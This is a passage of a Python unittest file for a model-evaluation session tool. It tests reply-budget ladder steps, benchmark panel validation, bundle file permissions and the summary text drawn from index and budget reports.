        self.assertIn("summary.txt could not be written (No space left on device). The text above is whole.", said)
        self.assertIn("[6/6] speed · speed-grid · done", said)
        self.assertRegex(said, r"Bundle    .*session-bundle\.tar\.gz \(\d+ KB\)")
        self.assertEqual([path.name for path in self.where.folder.iterdir() if "unfinished" in path.name], [])

    def test_a_bundle_is_for_its_owner_alone(self):
        before = os.umask(0o022)  # as a stock Ubuntu account has it
        try:
            self.call(steps=EVERY_KIND[:1])
            self.call("summary", "--with-private")
        finally:
            os.umask(before)
        self.assertEqual([stat.S_IMODE(self.where.bundle(private).stat().st_mode) for private in (True, False)], [0o600, 0o600])
        # Also where a bundle of an earlier version stood, open to all.
        os.chmod(self.where.bundle(True), 0o644)
        self.call("summary", "--with-private")
        self.assertEqual(stat.S_IMODE(self.where.bundle(True).stat().st_mode), 0o600)


class LadderTests(Session):
    """A reply-budget ladder as a step, and what a report of today's index gives to the text to paste back."""

    DEFINITION = made_index.CANDIDATE_5
    LADDER = step("ladder", "reply-budget", model="spark-x2.6-4b", panels=["gpqa-diamond-50-v1", "ifbench-30-v1"], limits=[8192, 16384, 32768], seed=3, hours=4, cards="1")

    def test_a_ladder_is_the_reply_budgets_own_command(self):
        queue_file(self.root, [self.LADDER, step("own", "reply-budget", model={"file": "Mine-Q4_K_M.gguf", "sampler": {"temperature": 0.6}, "sampler_source": SOURCE},
                                                 panels=["livecodebench-v6-30-v1"], slots=2)])
        queue = self.queue()
        ladder, own = (session.commands_for(one, self.where, queue, "/opt/python3.12")[-1] for one in queue["steps"])
        self.assertEqual(ladder[1:], [str(session.SCRIPTS["reply-budget"]), "run", "--model", "spark-x2.6-4b", "--panels", "gpqa-diamond-50-v1,ifbench-30-v1", "--limits", "8192,16384,32768",
                                      "--seed", "3", "--hours", "4", "--cards", "1", "--output", str(self.where.step(queue["steps"][0])), "--files", str(self.where.files),
                                      "--python", "/opt/python3.12"])
        self.assertEqual(own[2:8], ["run", "--model", str(self.where.files / "Mine-Q4_K_M.gguf"), "--sampler", "temperature=0.6", "--sampler-source"])
        # The words are ones the script's own parser takes, and its plan is asked for a listed model.
        with mock.patch.object(budget, "run", side_effect=lambda args: 0) as ran:
            self.assertEqual(budget.main(ladder[2:]), 0)
        self.assertEqual((ran.call_args[0][0].panels, ran.call_args[0][0].limits, ran.call_args[0][0].seed, ran.call_args[0][0].python), ("gpqa-diamond-50-v1,ifbench-30-v1", "8192,16384,32768", 3, "/opt/python3.12"))
        self.assertEqual(session.plan_commands(queue["steps"][0], self.where), [[sys.executable, str(session.SCRIPTS["reply-budget"]), "plan", "--model", "spark-x2.6-4b",
                                                                                 "--panels", "gpqa-diamond-50-v1,ifbench-30-v1", "--limits", "8192,16384,32768", "--seed", "3", "--hours", "4"]])
        self.assertEqual(session.plan_commands(queue["steps"][1], self.where), [])
        # What it needs from the machine: the tools of its panels' benchmarks, its card, and a sandbox where a panel's answers are programs.
        wants = [session.asks(one, index) for one in queue["steps"]]
        self.assertEqual((wants[0]["harnesses"], wants[0]["cards"], wants[0]["programs"], wants[0]["customer"]), ({"evalscope", "inspect"}, ["1"], None, False))
        self.assertEqual((wants[1]["programs"], wants[1]["cards"]), (("refused", "LiveCodeBench v6 has no ladder"), ["0"]))
        self.assertEqual(session.tool_folders(queue["steps"][0], index, ["0", "1"]), [lane.default_cache()])
        self.assertEqual(session.unknown_names(queue), [])

    def test_a_panel_without_a_ladder_is_said_before_anything_runs(self):
        queue_file(self.root, [step("a", "reply-budget", model="spark-x2.6-4b", panels=["tau2-retail-12-v1"]), step("b", "reply-budget", model="nobody-7b", panels=["chess-1"]),
                               step("c", "reply-budget", model="spark-x2.6-4b", panels=["gpqa-diamond-50-v1", "gpqa-diamond-100-v1"])])
        said = session.unknown_names(self.queue())
        self.assertEqual(len(said), 4)
        self.assertIn("step a: tau2-retail-12-v1 has no ladder: one conversation of tau2 retail is many replies", said[0])
        self.assertEqual((said[1].split(". ")[0], said[2]), ("step b: nobody-7b is not a listed model", "step b: unknown panel: chess-1"))
        self.assertEqual(said[3], "step c: gpqa-diamond-50-v1 and gpqa-diamond-100-v1 are the same benchmark. Give one panel of each")

    def test_a_ladder_runs_as_a_step_and_its_result_is_in_the_text_to_paste_back_and_in_the_bundle(self):
        code, said = self.call(steps=[self.LADDER])
        self.assertEqual((code, self.started(), self.events()[0]["role"]), (0, ["ladder"], "budget"))
        self.assertIn("    GPQA Diamond (gpqa-diamond-50-v1,ifbench-30-v1): A made-up result.", said)
        # With a report that the script's own writer made of two made-up rungs: each benchmark's result, in the report's sentence.
        folder = self.where.step(self.queue()["steps"][0])
        rungs = {limit: made_budget.finished(folder / "runs" / made_budget.GPQA / str(limit), made_budget.GPQA, limit) and folder / "runs" / made_budget.GPQA / str(limit) for limit in (16384, 32768)}
        result = budget.build_report({made_budget.GPQA: rungs})
        budget.write_report(folder, result)
        said = self.call("summary")[1]
        block = said[said.index("[1/1] ladder · reply-budget · done"):said.index("======== end")].splitlines()
        report = (folder / "budget-report.txt").read_text()
        lines = report.splitlines()  # under RESULT the report has its one-sentence result, and under that the account that the session's text takes
        conclusion = lines[next(number for number, line in enumerate(lines) if line.startswith("  RESULT   ")) + 1].strip()
        self.assertEqual(conclusion, result["benchmarks"][0]["conclusion"])
        self.assertEqual(block[1:], ["    GPQA Diamond (gpqa-diamond-50-v1): " + conclusion, "    Full report: steps/%s/budget-report.txt" % folder.name, ""])
        self.assertIn("ran out", conclusion)
        with tarfile.open(self.where.bundle()) as bundle:
            inside = {name.split("/%s/" % folder.name)[1] for name in bundle.getnames() if "/%s/" % folder.name in name}
        self.assertEqual(inside, {"budget-report.json", "budget-report.txt", "budget-report.html", *("runs/gpqa-diamond-50-v1/%d/%s" % (limit, name) for limit in rungs for name in ("report.json", "rescore.json"))})

    def test_an_index_run_of_today_says_whether_it_is_verified_and_how_its_replies_used_their_limit(self):
        steps = self.recorded([step("quick", "index", model="spark-x2.6-4b", tier="quick", cards="0")], quick="done")
        folder = self.index_run(self.where.step(steps["quick"]), "spark-x2.6-4b-q4_k_m", {"gpqa_diamond": 31, "ifbench": 15})
        report = (folder / "index-report.txt").read_text().splitlines()
        said = self.call("summary")[1]
        block = [line[4:] for line in said[said.index("[1/1] quick · index · done"):said.index("======== end")].splitlines()[1:]]
        # The line under the index that says it is verified, and the table with the two shares for each benchmark, both as the report has them.
        verified = "  The index        Verified: an offline regrade gave the same grades for every counted score, and no answer holds thinking text."
        self.assertIn(verified, report)
        self.assertIn(verified, block)
        table = next(n for n, line in enumerate(report) if line.startswith("component "))
        self.assertEqual(report[table].split()[:3] + report[table].split()[5:7], ["component", "answered", "score", "questions", "ran"])  # each row begins with the share that answered
        self.assertEqual([line for line in block if line.startswith(("component ", "GPQA Diamond ", "IFBench "))], report[table:table + 3])
        self.assertEqual([[line[19:27].strip(), line[62:69].strip()] for line in block if line.startswith(("GPQA Diamond ", "IFBench "))], [["90%", "10%"], ["83%", "17%"]])  # answered, ran out
        self.assertIn("Not in those figures, because this run did not ask them: quick LiveCodeBench v6, tau2 retail;", " ".join(block))
        self.assertEqual(block[-2], "3 lines under \"Read before using a score\" are in the full report. Full report: steps/%s/index-report.txt" % steps["quick"]["key"])
        # A score that is not verified is said in the same place, with the reason.
        (folder / "runs/ifbench/rescore.json").unlink()
        with redirect_stdout(io.StringIO()):
            self.assertEqual(index.main(["report", "--output", str(folder)]), 0)
        said = self.call("summary")[1]
        self.assertIn("      The index        Not verified: IFBench: ", said)
        # It also stands with the number, beside the estimate and the replies that never answered.
        self.assertIn("              Not verified: IFBench\n", said)
        self.assertNotIn("The index        Verified: ", said)


if __name__ == "__main__":
    unittest.main()
